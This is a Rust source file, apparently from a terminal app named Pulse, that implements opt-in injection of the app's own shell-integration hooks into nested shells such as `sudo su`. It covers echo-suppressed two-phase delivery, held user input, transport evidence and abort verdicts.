//! nested-shell-hooks: making a nested shell a FIRST-CLASS hooked shell.
//!
//! The gap this closes (field-confirmed on four live ssh terminals, all four
//! with `nested_chain.cli_cwd = null` and `inner_cli = null` while claude was
//! running inside their `sudo su` root shells): Pulse's block integration is
//! delivered ONCE, as a one-shot rcfile the login shell sources
//! (`bootstrap::write_bashrc_remote`), and that rcfile deletes itself. A
//! `sudo su` starts a BRAND-NEW bash which never sourced any of it — so the
//! nested shell has no token, no PROMPT_COMMAND/DEBUG hooks, no OSC 133/7717,
//! no cwd reporting. Everything downstream fails from that one gap: no blocks,
//! no composer integration ("no Pulse integration in this shell"), no inner-CLI
//! attribution, therefore no `cli_cwd`, therefore an incomplete breadcrumb,
//! therefore v0.1.13's nested auto-resume could never arm in the field.
//!
//! The fix is symmetrical with how the OUTER shell got hooked: when the
//! tracker WITNESSES a nested-shell episode opening in an already-hooked
//! terminal (`Core::open_nested_chain` — the same single site for a
//! user-typed `sudo su` and for the F2 engine's auto-typed one), the daemon
//! mints a fresh token, registers it alongside the terminal's outer token
//! (`blocks::BlockStore::push_nested_token`), and types the hook body into
//! the new shell. This is Pulse's own runtime hook in a shell it watched
//! being spawned — exactly what the login rcfile is — NOT a change to the
//! user's profile: nothing is ever written to the remote filesystem and no rc
//! file on disk is touched, anywhere ([[no-shell-tampering]]).
//!
//! Delivery is two-phase because a tty echoes bytes when they ARRIVE, not
//! when the shell reads them: writing the reader line and its payload in one
//! go would echo the whole base64 wall. So phase 1 types the reader line
//! (`bootstrap::NESTED_READER`) and waits for its echo to COME BACK and
//! settle — which proves the remote shell has accepted and is executing it,
//! so `stty -echo` runs before the payload can arrive — and phase 2 then
//! writes the tagged base64 payload lines invisibly. Silence alone is never
//! taken as that proof (it is what a slow link looks like before the echo
//! arrives), and the deadline that bounds the wait grows with the link
//! measured on the echo itself (`ECHO_QUIET`, `echo_deadline`).
//!
//! Between the reader and its payload the shell is parked in the reader's
//! `read`s, and whatever reaches it next is what they consume. So every byte
//! of user input goes through `write_user_input`, and that and every line
//! Pulse types are serialized on the terminal's PTY writer lock: input in
//! that window is HELD and written right after the payload, a line submitted
//! before the reader makes the injection wait for the shell's answer to it,
//! and the reader itself evaluates nothing unless all four lines carry
//! Pulse's tags.
//!
//! The seam is then made to read as if NOTHING was typed. The reader line is
//! the only thing a terminal ever echoes, and phase 2 aims an erase payload
//! at it: `erase_start_row` asks the daemon's own mirror for the row that
//! echo starts on and returns one ONLY when the region from there to the
//! cursor holds exactly our line and nothing else, so the shell's
//! `\033[<row>;1H\033[J` can only ever wipe our own output before repainting
//! its prompt in place. Anything the mirror does not vouch for (the echo
//! scrolled off, the shell redrew, alt-screen) declines the erase and leaves
//! the line honestly visible. The journal keeps the literal truth — echo,
//! erase and all — and every renderer reproduces the same clean screen from
//! it, so no render-side special case exists anywhere. Nothing of the
//! injection reaches bash's history either, and it can never become a block
//! record (no hooks exist in that shell yet, and the parent's DEBUG trap is
//! process-local), so the sidebar, block history and Ctrl-R corpus never see
//! it.
//!
//! Every abort is honest and leaves the shell EXACTLY as it is today: a
//! credential prompt pending, an alt-screen TUI, an unknown shell family, a
//! chain deeper than the token cap, a payload that never announced itself —
//! each logs its reason and the terminal keeps working, unhooked in that
//! nested world, with the manual notice v0.1.13 already prints.

use super::*;
use std::io::Write;

// ───────────── R13 (Neon 1 F5, Astra lock table): deferred logging ─────────────
//
// The daemon's logger writes a file synchronously. Nothing here logs while
// it holds a terminal's PTY writer or the global `nesthooks` map: a path
// that takes the writer opens a `LogDefer` scope FIRST (so it is dropped
// AFTER the writer guard), and every line logged inside the scope through
// `emit_log` (this file's `ninfo!`/`nwarn!`) is buffered and written when
// the outermost scope ends.

thread_local! {
    static DEFERRED: std::cell::RefCell<Option<Vec<(log::Level, String)>>> = const { std::cell::RefCell::new(None) };
}

/// TEST ONLY (R13): which locks the logging thread holds at each line
/// actually written (the test installs the probe on its own thread).
#[cfg(test)]
pub(super) type LockProbe = Box<dyn Fn() -> Vec<&'static str>>;
#[cfg(test)]
thread_local! {
    pub(super) static LOG_PROBE: std::cell::RefCell<Option<LockProbe>> = const { std::cell::RefCell::new(None) };
    pub(super) static LOG_SEEN: std::cell::RefCell<Vec<(String, Vec<&'static str>)>> = const { std::cell::RefCell::new(Vec::new()) };
}

/// A deferral scope: lines logged through `emit_log` on this thread while
/// it lives are written when the OUTERMOST scope is dropped.
pub(super) struct LogDefer {
    outer: bool,
}

impl LogDefer {
    pub(super) fn new() -> Self {
        let outer = DEFERRED.with(|d| {
            let mut d = d.borrow_mut();
            if d.is_none() {
                *d = Some(Vec::new());
                true
            } else {
                false
            }
        });
        LogDefer { outer }
    }
}

impl Drop for LogDefer {
    fn drop(&mut self) {
        if self.outer {
            let lines = DEFERRED.with(|d| d.borrow_mut().take()).unwrap_or_default();
            for (level, msg) in lines {
                emit_now(level, msg);
            }
        }
    }
}

/// Log `msg` now, or at the end of this thread's deferral scope.
pub(super) fn emit_log(level: log::Level, msg: String) {
    let left = DEFERRED.with(|d| match d.borrow_mut().as_mut() {
        Some(v) => {
            v.push((level, msg));
            None
        }
        None => Some(msg),
    });
    if let Some(msg) = left {
        emit_now(level, msg);
    }
}

fn emit_now(level: log::Level, msg: String) {
    #[cfg(test)]
    LOG_PROBE.with(|p| {
        if let Some(f) = p.borrow().as_ref() {
            let held = f();
            LOG_SEEN.with(|s| s.borrow_mut().push((msg.clone(), held)));
        }
    });
    log::log!(level, "{msg}");
}

macro_rules! ninfo {
    ($($t:tt)*) => { emit_log(log::Level::Info, format!($($t)*)) };
}
macro_rules! nwarn {
    ($($t:tt)*) => { emit_log(log::Level::Warn, format!($($t)*)) };
}

/// R13 (r13-b B6): how many KEYSTROKES `bytes` are — one per UTF-8 scalar,
/// one per escape sequence (CSI `ESC [ … final`, SS3 `ESC O x`, an
/// Alt-prefixed key `ESC x`, a lone ESC), so an arrow key counts once.
///
/// R16 (Astra 13): a win32-input-mode key-UP record counts nothing — it is
/// the second half of its key's down/up pair (the GUI ships one pair per
/// press), so a pair is ONE keystroke (R15 counted two).
pub(crate) fn keystrokes(bytes: &[u8]) -> usize {
    count_keys(bytes, &mut KeyDec::Ground)
}

/// R16 (Astra 13): the keystrokes of `bytes` a write that took its first
/// `from` bytes did NOT deliver whole — every key with a byte past the cut
/// (R15 counted the unsent BYTES as keys of their own: the rest of a cut
/// win32 record read as a dozen characters). A key the cut split is not
/// delivered (the console never sees a whole record); a key-up whose
/// key-down went through is no keystroke of its own.
pub(crate) fn keys_from(bytes: &[u8], from: usize) -> usize {
    let mut st = KeyDec::Ground;
    let taken = count_keys(&bytes[..from.min(bytes.len())], &mut st);
    // (A prefix that ends inside a key counted that key: it is not whole.)
    let whole = if st == KeyDec::Ground { taken } else { taken.saturating_sub(1) };
    keystrokes(bytes).saturating_sub(whole)
}

/// R16 (Astra 13): the keystroke decoder's state between two chunks of ONE
/// contiguous input stream (the chunks a discarding wait discards one after
/// another): a sequence cut by a chunk boundary is counted once, where it
/// starts — R15 counted each chunk on its own, so the tail of a cut
/// sequence read as several characters.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub(super) enum KeyDec {
    #[default]
    Ground,
    /// After ESC.
    Esc,
    /// Inside a CSI (parameters, intermediates) — up to its final byte.
    Csi,
    /// After `ESC O`: one more byte.
    Ss3,
    /// `n` more bytes of a character already counted (a UTF-8 tail, or an
    /// Alt-prefixed one).
    Skip(u8),
}

/// The keystroke counter (see `keystrokes`), from decoder state `st` (left
/// where `bytes` ends).
fn count_keys(bytes: &[u8], st: &mut KeyDec) -> usize {
    let mut n = 0;
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        match *st {
            KeyDec::Ground if b == 0x1b => {
                if let Some((len, f)) = win32_record(&bytes[i..]) {
                    if !win32_key_up(&f) {
                        n += 1;
                    }
                    i += len;
                    continue;
                }
                n += 1;
                *st = KeyDec::Esc;
            }
            KeyDec::Ground => {
                n += 1;
                let tail = utf8_len(b) - 1;
                if tail > 0 {
                    *st = KeyDec::Skip(tail as u8);
                }
            }
            KeyDec::Esc => match b {
                b'[' => *st = KeyDec::Csi,
                b'O' => *st = KeyDec::Ss3,
                // A lone ESC, then another key starting with ESC.
                0x1b => n += 1,
                c => {
                    let tail = utf8_len(c) - 1;
                    *st = if tail > 0 { KeyDec::Skip(tail as u8) } else { KeyDec::Ground };
                }
            },
            KeyDec::Csi => {
                // Parameters and intermediates, then one final byte.
                if (0x40..=0x7e).contains(&b) {
                    *st = KeyDec::Ground;
                }
            }
            KeyDec::Ss3 => *st = KeyDec::Ground,
            KeyDec::Skip(k) => *st = if k > 1 { KeyDec::Skip(k - 1) } else { KeyDec::Ground },
        }
        i += 1;
    }
    n
}

/// One COMPLETE win32-input-mode key record at the start of `b`
/// (`ESC [ Vk ; Sc ; Uc ; Kd ; Cs ; Rc _`, microsoft/terminal spec #4999 —
/// the GUI's `win32_input::encode_key`): its length and its fields as
/// written (an omitted field is empty). None: not one (or cut short).
fn win32_record(b: &[u8]) -> Option<(usize, Vec<&[u8]>)> {
    let body = b.strip_prefix(b"\x1b[")?;
    let end = body.iter().position(|c| !(c.is_ascii_digit() || *c == b';'))?;
    (body[end] == b'_').then(|| (end + 3, body[..end].split(|c| *c == b';').collect()))
}

/// A record's key-UP (`Kd` 0).
fn win32_key_up(f: &[&[u8]]) -> bool {
    f.get(3).is_some_and(|kd| *kd == b"0")
}

/// R16 (Astra 1a HIGH): does win32 record `rec` (fields `f`) SUBMIT a line?
/// An Enter key-down — THE definition, `persist::win32_enter_down`, the
/// one the password re-arm keys on — or any other key-down whose character
/// is CR or LF (Ctrl+M, Ctrl+J: conhost hands the shell that character).
fn win32_submits(rec: &[u8], f: &[&[u8]]) -> bool {
    super::persist::win32_enter_down(rec) || (f.get(3).is_some_and(|kd| *kd == b"1") && f.get(2).is_some_and(|uc| *uc == b"13" || *uc == b"10"))
}

/// R16 (Astra 1a HIGH): where the first SUBMITTED line of `bytes` ends —
/// just past a literal CR or LF, or past a win32-input-mode submission
/// record (`win32_submits`) and the key-up of the same key that follows it
/// at once (the pair stays one piece). None: no submission (the tail of an
/// unsubmitted line).
///
/// In win32-input-mode (a ConPTY tab whose conhost negotiated it — every
/// pwsh/cmd tab with a typed `ssh`) the GUI ships Enter as a key-down/up
/// record pair and never as a CR: R15 split held input on CR/LF only, so
/// every line typed that way was ONE piece, judged once and written at
/// once — several submitted commands in the one write the LEAD DECISION
/// bounds to a single line. Judged on the whole held buffer (every chunk
/// held, in order), a submission is found however the chunks were cut.
pub(super) fn submission_end(bytes: &[u8]) -> Option<usize> {
    let mut i = 0;
    while i < bytes.len() {
        match bytes[i] {
            b'\r' | b'\n' => return Some(i + 1),
            0x1b => match win32_record(&bytes[i..]) {
                Some((len, f)) if win32_submits(&bytes[i..i + len], &f) => {
                    let mut end = i + len;
                    if let Some((up, g)) = win32_record(&bytes[end..]) {
                        if win32_key_up(&g) && g.first() == f.first() {
                            end += up;
                        }
                    }
                    return Some(end);
                }
                Some((len, _)) => i += len,
                None => i += 1,
            },
            _ => i += 1,
        }
    }
    None
}

fn utf8_len(b: u8) -> usize {
    match b {
        0xf0..=0xf7 => 4,
        0xe0..=0xef => 3,
        0xc0..=0xdf => 2,
        _ => 1,
    }
}

/// Output must be quiet this long after the witnessed opener before the
/// reader line is typed — the same settle rule `reestablish` types under
/// (long enough for `sudo su` to paint its prompt, short enough to feel
/// instant).
const OPEN_QUIET: Duration = Duration::from_millis(700);

/// An opener that never settles within this window abandons the injection —
/// never type into a world in an unknown state.
const OPEN_TIMEOUT: Duration = Duration::from_secs(20);

/// After the reader line is typed, its echo must have COME BACK — and the
/// mirror must show our whole line, exactly where it was typed — and then
/// been quiet this long before the payload lines are written.
///
/// "Came back" is load-bearing and is checked separately (`Phase::AwaitEcho`'s
/// `rtt`). A journal that has not grown is equally consistent with "the echo
/// came and settled" and "the reader has not even reached the far end yet",
/// and on any link slower than this the second one is the truth: v0.1.14-21
/// fired on silence alone, so at ~600ms RTT the payload left before its
/// reader had been executed. The mirror could not yet vouch for a line it had
/// never seen, so the erase declined and the reader stayed on screen; and on a
/// loaded host the payload landed while `stty -echo` was still being exec'd,
/// so the base64 hook body printed too (field screenshot `wan600-02`,
/// rig-reproduced). The echo of our full line is the proof that the shell has
/// accepted it; the payload then needs one more trip to arrive, by which time
/// `stty -echo` has long run.
const ECHO_QUIET: Duration = Duration::from_millis(250);

/// The settle when the echo came back but the mirror does not vouch for our
/// whole line (a shell that redrew it, a line that scrolled): the shell still
/// demonstrably received it, so the payload goes out once things have been
/// quiet for this long or one measured round trip, whichever is longer. The
/// line will stay visible (the erase gate declines), never the payload.
const ECHO_QUIET_UNVOUCHED: Duration = Duration::from_secs(1);

/// ...and if no proof ever arrives, the payload is written ANYWAY at the
/// deadline. The reader line's `read` builtins block the shell until they get
/// their lines: abandoning after phase 1 would leave the user's shell wedged,
/// so this deadline must always fire. (Worst case the reader line stays
/// visible — never a broken shell.)
///
/// Adaptive, like completion's (`completion::comp_budget`, the same policy
/// function): before anything has been measured the deadline is the floor —
/// exactly the constant it replaces, so nothing gets shorter — and once the
/// first byte of the echo lands it grows to eight measured round trips,
/// clamped. A link slower than the floor still gets its echo measured before
/// the floor fires, because the measurement is the echo's FIRST byte.
const ECHO_DEADLINE_MIN: Duration = Duration::from_secs(5);
const ECHO_DEADLINE_MAX: Duration = Duration::from_secs(20);

/// The most user input held back while the shell is parked in our reads
/// (see `InputRoute::Hold`). Past it — a large paste — the payload goes out
/// at once and everything held follows it: nothing is ever dropped, and the
/// worst case is the old one (a visible line), not a wedged hold.
const HOLD_CAP: usize = 64 * 1024;

/// How long the injected shell has to announce itself with its own `init`
/// hook before the injection is declared a graceful skip (unknown shell
/// family, no `base64`, a shell that ate the payload). Generous: the payload
/// runs before the shell's next prompt, but a busy remote can lag.
const INIT_TIMEOUT: Duration = Duration::from_secs(10);

/// One nested-shell hook injection in flight.
#[derive(Debug, Clone)]
pub(super) struct NestHook {
    /// 1 for the first `sudo su`, 2 for a `su - deploy` inside it, …
    depth: usize,
    /// The lines to type (reader + four tagged payload lines).
    inj: bootstrap::NestedInjection,
    phase: Phase,
    /// The opener that started this episode — logged, never re-typed.
    opener: String,
    /// User input that arrived while the shell was parked in our `read`s
    /// (`Phase::AwaitEcho`). It is written right AFTER the payload, under the
    /// same writer lock, so the reads can only ever consume Pulse's lines and
    /// the user's bytes reach the shell intact, in order, once the reads are
    /// satisfied. M1: released only to the shell it was typed for (see
    /// `held_owner`) — otherwise discarded, never typed elsewhere.
    held: Vec<u8>,
    /// M1: the hook token of the shell this injection is for (its own, for
    /// a hook injection; the guard's, for a late payload) — the identity a
    /// held-input release is bound to (not the depth alone: a replacement
    /// shell at that depth is not the same owner).
    token: String,
    /// remote-persistence: a payload armed LATE (a typed promotion after a
    /// slow delivery, an upload step, a consented re-arm) carries the whole
    /// episode it was made for. Re-checked under the writer lock right
    /// before the reader is typed: the spawn, the opener (host), the
    /// consent, the depth, the token and the running program must all
    /// still be what they were — otherwise nothing is typed.
    guard: Option<PayloadGuard>,
    /// N2/R10: an UNGUARDED injection's transport evidence (see
    /// `Evidence`). A Win32 ssh is looked for again right before the reader
    /// is typed: at arm time (the opener's exec hook) it has not started yet.
    evidence: Evidence,
    /// R10: THIS injection's identity. Every step decided for an entry (the
    /// pump's ticks, a held-input overflow, a removal that waited for the
    /// writer) acts only on the entry with this serial — never on another
    /// one armed under the same terminal id meanwhile.
    serial: u64,
    /// R10: the in-band upload (its token) this payload is a step of — the
    /// upload a stand-down or a failed guard ends (never another one).
    /// R11 (Astra 6): with the step it is (the upload phase it answers):
    /// re-checked when the entry is installed and again under the writer
    /// before the reader and the payload are typed.
    upload: Option<(String, super::persist::UpStep)>,
    /// R13 (Astra 8): whether input is waiting for this injection's
    /// acknowledgement — tracked on its own, never read off `held`'s length
    /// (R12's `!held.is_empty()`: an overflow that discarded the hold
    /// emptied it, and the next chunk of the same paste went through the
    /// open route before any acknowledgement).
    waiting: AckWait,
    /// R13 (Astra 8): the injected shell's EXACT, LIVE acknowledgement of
    /// this injection's payload (see `Core::nesthook_acknowledged`) — the
    /// only thing that releases input waiting for it.
    ack: Option<Ack>,
    /// R14 (Astra 4a): when that acknowledgement was taken — what waits for
    /// it is released only once the ingest has caught up with the PTY
    /// (`Core::ingest_drained`), and is discarded if it never does within
    /// `RELEASE_DRAIN_MAX` of the acknowledgement.
    acked_at: Option<Instant>,
    /// R15 (Opus A L2, Neon 1/2): the ingest WATERMARK the next delayed
    /// piece waits for — the reader's cumulative read count taken at the
    /// verdict that found the ingest behind, and when (see
    /// `Core::ingest_reached`). R14 waited for `in_flight == 0`, which a
    /// sustained stream may never show: the release starved and was
    /// discarded although its shell was plainly in front.
    drain_mark: Option<(u64, Instant)>,
    /// R15 (Astra 2a): why input is discarded while `waiting` is
    /// `AckWait::Discard` (an overflow, or evidence that can never release
    /// it) — the discard event's reason.
    discard_why: &'static str,
    /// R16 (Opus A R15-1): the spawn generation the exact, live
    /// acknowledgement (`ack`) was read from — what an `Evidence::Unknown`
    /// injection's held input is released on (that spawn still running),
    /// line by line (`Core::held_owner`).
    acked_gen: Option<u64>,
    /// R16 (LEAD DECISION): when this entry's reader was quarantined — the
    /// quarantine is bounded (`QUARANTINE_MAX`, `Core::lift_quarantine`).
    quarantined_at: Option<Instant>,
    /// R16 (Astra 13): the keystroke decoder across the chunks this
    /// entry's discarding wait discards (one contiguous input stream).
    discard_dec: KeyDec,
}

/// R14 (Astra 4a): how long input waiting for an acknowledged shell may
/// wait for the ingest to catch up (an exit already read off the PTY must
/// be seen before the release) before it is discarded instead. R15: counted
/// from the watermark the piece waits for (the ingest's lag), not from the
/// acknowledgement — a long release under sustained output is not stalled.
const RELEASE_DRAIN_MAX: Duration = Duration::from_secs(2);

/// R16 (LEAD DECISION — never brick the terminal): the longest a reader
/// whose write failed part-way keeps input out (discarded and said) while
/// its endpoint stays open; then input flows as in any terminal.
const QUARANTINE_MAX: Duration = Duration::from_secs(5);

/// R13 (Astra 8): input waiting for an injection's acknowledgement.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AckWait {
    /// Nothing waits: input follows the phase's own route.
    No,
    /// Bytes are retained (`held`); later input queues behind them.
    Hold,
    /// The hold overflowed and was discarded: everything typed until the
    /// wait ends is discarded too (a split paste's tail never runs alone).
    Discard,
}

/// R13: what the injected shell acknowledged.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Ack {
    /// Its own `init` hook, carrying this injection's token.
    Hooks,
    /// The reader's "no hooks here" note (Section A: a shell the bodies do
    /// not fit, or a payload it could not evaluate), carrying the token.
    NoHooks,
}

/// R13 (Opus A R12-1, agreed with Section A): the `kind` of the nested
/// reader's "no hooks here" `hnote` (`{"v":1,"kind":"nohook","why":…}`,
/// under the injection's own token).
pub(crate) const NOHOOK_KIND: &str = super::bootstrap::NOHOOK_KIND;

/// R10: the source of `NestHook::serial`.
static NEXT_SERIAL: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);

/// R10: how an UNGUARDED injection's held input proves that the shell it was
/// typed for is still the one reading the tty — i.e. that the link to it
/// cannot have dropped the tty back to a shell nearer the user. Unknown
/// never authorizes a release (R9 read an empty ssh list as "alive").
#[derive(Debug, Clone)]
pub(super) enum Evidence {
    /// The nested world has no transport of its own: the tab's PTY child is
    /// the ssh itself (a Pulse ssh terminal), or the nested shell runs in
    /// the tab's own world (`sudo su` in WSL). The tab's spawn generation is
    /// the evidence: if that spawn still runs, so does the transport.
    Spawn(u64),
    /// The world was crossed into through a Win32 ssh.exe below the tab's
    /// shell (spawn generation, the watched processes). One of them must
    /// still run; none found yet is no evidence.
    Watched(u64, Vec<std::sync::Arc<super::procinfo::ProcWatch>>),
    /// Crossed through a transport Pulse cannot observe (a WSL or MSYS ssh,
    /// `wsl`/`docker exec` from pwsh, a second hop): nothing authorizes.
    Unknown,
}

impl Evidence {
    /// Does this evidence prove the transport alive, with the tab's spawn
    /// now `gen_now`? (A zero-timeout wait per watched process.)
    pub(super) fn proves(&self, gen_now: Option<u64>) -> bool {
        match self {
            Evidence::Spawn(g) => gen_now == Some(*g),
            Evidence::Watched(g, w) => gen_now == Some(*g) && super::persist::transport_proven(w),
            Evidence::Unknown => false,
        }
    }

    /// R11 (Astra 4): does this evidence vouch for held input typed for the
    /// depth-`depth` shell of an injection, released at `at`?
    ///
    /// Only a Win32 ssh spawned for THIS hop (`Watched` at depth 1: the
    /// episode's own process, `persist::episode_ssh`) is evidence about the
    /// shell itself at any moment — its exit hands the tty back. Everything
    /// else says nothing about the nested shell: the tab's spawn (`Spawn`)
    /// survives a `sudo su` exit, and a crossing hop's ssh survives the exit
    /// of a shell opened inside it. Those vouch only for the bytes that
    /// follow the injection's OWN payload under the same writer hold — the
    /// shell then demonstrably parked in its reads.
    ///
    /// R12 (Astra 4): not even those — writing the payload proves only that
    /// SOME shell took the tagged no-op lines (a parent shell accepts them
    /// just as well after `sudo su` exited). The bytes wait for the child
    /// reader's own acknowledgement — the injected shell's `init`, carrying
    /// its token at its depth (`Release::Acknowledged`) — or are discarded.
    pub(super) fn vouches(&self, gen_now: Option<u64>, depth: usize, at: Release) -> bool {
        self.proves(gen_now) && (self.own_hop(depth) || at == Release::Acknowledged)
    }

    /// R12: does this evidence vouch for the shell ITSELF at any moment (a
    /// hop's own ssh) — or only once that shell acknowledged its payload?
    fn own_hop(&self, depth: usize) -> bool {
        depth == 1 && matches!(self, Evidence::Watched(..))
    }

    /// A watched transport whose process was not found yet.
    fn pending(&self) -> bool {
        matches!(self, Evidence::Watched(_, w) if w.is_empty())
    }
}

/// R11: where a release of held input happens (see `Evidence::vouches`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Release {
    /// Right after the injection's own payload, under the same writer hold.
    AfterOwnPayload,
    /// R12 (Astra 4): after the injected shell acknowledged its payload —
    /// its own `init` hook (its token, at its depth) came back.
    Acknowledged,
    /// Anywhere else: a stand-down, a supersede, an overflow whose
    /// injection is gone.
    Elsewhere,
}

/// R11 (Neon 2 N10-4), pure: the hops of an injection at `depth` for
/// `opener`, given the recorded `chain` — one per registered depth. Depth
/// 1: its own opener. Deeper: the chain, only when it accounts for every
/// depth (exactly `depth` hops, the last one this opener). None: it does
/// not (a repeated identical hop collapsed into one, the cap dropped one, a
/// re-witnessed opener kept stale ones) — a crossing hop may be missing.
pub(crate) fn injection_hops(chain: &[String], depth: usize, opener: &str) -> Option<Vec<String>> {
    match depth {
        0 => None,
        1 => Some(vec![opener.trim().to_string()]),
        d => (chain.len() == d && chain.last().is_some_and(|l| l.trim() == opener.trim())).then(|| chain.to_vec()),
    }
}

/// The class of transport evidence an episode can have (pure): the tab's
/// shell `family` and the episode's openers so far (`hops`, the one being
/// armed included). pwsh/cmd reach a POSIX world only through a crossing
/// opener: exactly one, a Win32 ssh, is observable. A hook-fed family (a
/// Pulse ssh terminal, WSL) needs no transport for a non-crossing nested
/// shell; any crossing hop inside it is invisible to Pulse.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum EvidenceKind {
    Spawn,
    Watched,
    Unknown,
}

pub(crate) fn evidence_kind(family: &crate::state::ShellFamily, hops: &[&str]) -> EvidenceKind {
    use crate::state::ShellFamily;
    let crossing: Vec<&str> = hops.iter().copied().filter(|h| crate::daemon::tracker::crosses_to_posix(h)).collect();
    match family {
        ShellFamily::Pwsh | ShellFamily::Cmd => match crossing.as_slice() {
            [first] if crate::daemon::tracker::typed_ssh_argv(first).is_some() => EvidenceKind::Watched,
            _ => EvidenceKind::Unknown,
        },
        ShellFamily::Ssh { .. } | ShellFamily::WslShell { .. } | ShellFamily::Other => {
            if crossing.is_empty() {
                EvidenceKind::Spawn
            } else {
                EvidenceKind::Unknown
            }
        }
    }
}

/// M1: who held input belongs to (copied out of a `NestHook`).
#[derive(Clone)]
pub(super) struct HeldOwner {
    /// R14: the injection it was copied from (a discard's episode).
    serial: u64,
    depth: usize,
    token: String,
    guard: Option<PayloadGuard>,
    evidence: Evidence,
    /// R16 (Opus A R15-1): the spawn its shell's exact, live
    /// acknowledgement was read from (None: not acknowledged).
    acked_gen: Option<u64>,
}

impl HeldOwner {
    /// The evidence a release of this owner's bytes is judged on (a
    /// guarded payload: its episode's watched ssh; otherwise the entry's).
    fn evidence_for_release(&self) -> Evidence {
        match &self.guard {
            Some(pg) => Evidence::Watched(pg.gen, pg.ssh.clone()),
            None => self.evidence.clone(),
        }
    }

    fn of(e: &NestHook) -> Self {
        let token = e.guard.as_ref().map_or_else(|| e.token.clone(), |g| g.token.clone());
        HeldOwner { serial: e.serial, depth: e.depth, token, guard: e.guard.clone(), evidence: e.evidence.clone(), acked_gen: e.acked_gen }
    }
}

/// R10: how `write_user_input`'s bytes were routed by the injection.
enum Routed {
    /// Not the injection's: the caller writes them now.
    Caller,
    /// Held (or discarded with the hold they overflowed).
    Held,
    /// Written here, after the injection's payload and held bytes.
    Written,
    /// R15 (Astra 2b): the terminal is being deleted — nothing is written
    /// (the caller writes nothing either).
    Closed,
}

/// R14 (Astra 14): what became of an overflowing chunk handed to the
/// payload write — so it is counted exactly once.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ChunkFate {
    /// No chunk was handed over.
    None,
    /// Written (or retained behind the payload for the acknowledgement).
    Written,
    /// Discarded AND counted where that was decided.
    Counted,
    /// Not written and not counted: the caller says it.
    Untouched,
}

/// R13 (Astra 9): what retiring an entry under the writer did.
enum Retired {
    /// The caller's precondition failed: nothing was touched.
    PreFailed,
    /// The entry was not (any longer) in flight.
    Gone,
    /// The entry stays, quarantined: its reader may be parked in its reads
    /// (a write into it failed part-way, now or before).
    Quarantined,
    /// Removed (its parked reader, if any, completed first).
    Removed(Box<NestHook>),
}

/// The immutable episode a late payload was armed for (see `NestHook`).
#[derive(Debug, Clone)]
pub(super) struct PayloadGuard {
    /// The terminal's spawn generation at arm time.
    pub gen: u64,
    /// J7: the episode's transport at arm time — the Win32 ssh.exe below the
    /// tab's shell, watched by handle (none: a WSL tab, a wrapper ssh). One
    /// of them must still run when the payload is typed.
    pub ssh: Vec<std::sync::Arc<super::procinfo::ProcWatch>>,
    pub depth: usize,
    /// The hook token of the depth-`depth` shell.
    pub token: String,
    /// The episode's opener (`ssh host`), verbatim.
    pub opener: String,
    /// The host key whose persistence consent the payload relies on.
    pub key: String,
}

#[derive(Debug, Clone, Copy)]
enum Phase {
    /// Armed at the witnessed opener; watching for output quiescence before
    /// the reader line is typed. `answer_from` is the journal length when the
    /// user last SUBMITTED a line here: until output grows past it the shell
    /// has not visibly answered that line, so its prompt row on screen is
    /// stale (see `open_action`'s `answer_pending`).
    AwaitQuiet {
        armed: Instant,
        last_len: u64,
        last_change: Instant,
        answer_from: Option<u64>,
    },
    /// The reader line was typed; waiting for its echo to come back and
    /// settle before the payload lines are written (see `ECHO_QUIET`).
    /// `rtt` is set the first time the journal grows after `sent`: the
    /// measured round trip, and the proof that the echo was observed.
    AwaitEcho {
        sent: Instant,
        last_len: u64,
        last_change: Instant,
        rtt: Option<Duration>,
    },
    /// R14 (Astra 4c): the payload lines are being written (under the
    /// writer). The reader is EXPOSED — parked in its reads until every
    /// line is in — so the entry may be removed only by a path holding the
    /// writer (which waits for this write to end): a failed or partial
    /// write then still finds it to quarantine. R13 moved straight to
    /// `AwaitInit` before writing, which a removal under the map alone
    /// took for "nothing parked".
    Payload,
    /// The payload was written; waiting for the injected shell's `init`.
    AwaitInit { sent: Instant },
    /// The injected shell announced itself: this nested world is hooked.
    Hooked,
    /// R13 (Astra 9): a write into a typed reader (its reader line, its
    /// payload, or its neutral completion) failed part-way: the shell may
    /// still be parked in the reads, waiting for lines. Nothing more is
    /// written to it — no payload, no upload terminator, no user input
    /// (discarded and said) — until its endpoint is known closed.
    Quarantined,
}

/// Why an injection was not armed (pure verdict, table-tested).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum ArmVerdict {
    /// Inject.
    Arm,
    /// The terminal's OWN shell never hooked — there is no witnessed
    /// episode to trust and no prompt lane to inject at (a hookless spawn
    /// keeps its pre-nested behavior exactly).
    NotHooked,
    /// pwsh/cmd, and the opener does not cross into a POSIX world: the hook
    /// body is bash/zsh, and a nested `bash`/`sudo su` typed at a Windows
    /// prompt lands in whatever happens to be on PATH — a world Pulse never
    /// set up. (typed-ssh-nested: a CROSSING opener — `ssh <host>`, `wsl`,
    /// `docker exec -it … bash` — does reach a POSIX world in one step and
    /// is armed even from pwsh.)
    WrongFamily,
    /// `ShellCfg.auto_reestablish` off — the one switch that governs Pulse
    /// typing into the user's shell on its own.
    OptedOut,
    /// A Claude-KIND terminal: its pin lifecycle owns it.
    PinnedKind,
    /// The nested chain is deeper than the token cap.
    TooDeep,
}

/// The launch/witness-time arm gate (pure). `hooked` is the spawn's real
/// hook verdict, `posix_world` that the nested shell will run in a POSIX
/// world the bash/zsh hook body fits — the family is hook-fed (WSL/ssh) OR
/// the opener crosses into one (typed-ssh-nested) — `opt_in` the
/// per-terminal switch, `claude_kind` the pinned terminal class, `depth` the
/// nested tokens already registered.
pub(crate) fn arm_verdict(
    hooked: bool,
    posix_world: bool,
    opt_in: bool,
    claude_kind: bool,
    depth: usize,
) -> ArmVerdict {
    if claude_kind {
        return ArmVerdict::PinnedKind;
    }
    if !posix_world {
        return ArmVerdict::WrongFamily;
    }
    if !hooked {
        return ArmVerdict::NotHooked;
    }
    if !opt_in {
        return ArmVerdict::OptedOut;
    }
    if depth >= blocks::NESTED_TOKEN_MAX {
        return ArmVerdict::TooDeep;
    }
    ArmVerdict::Arm
}
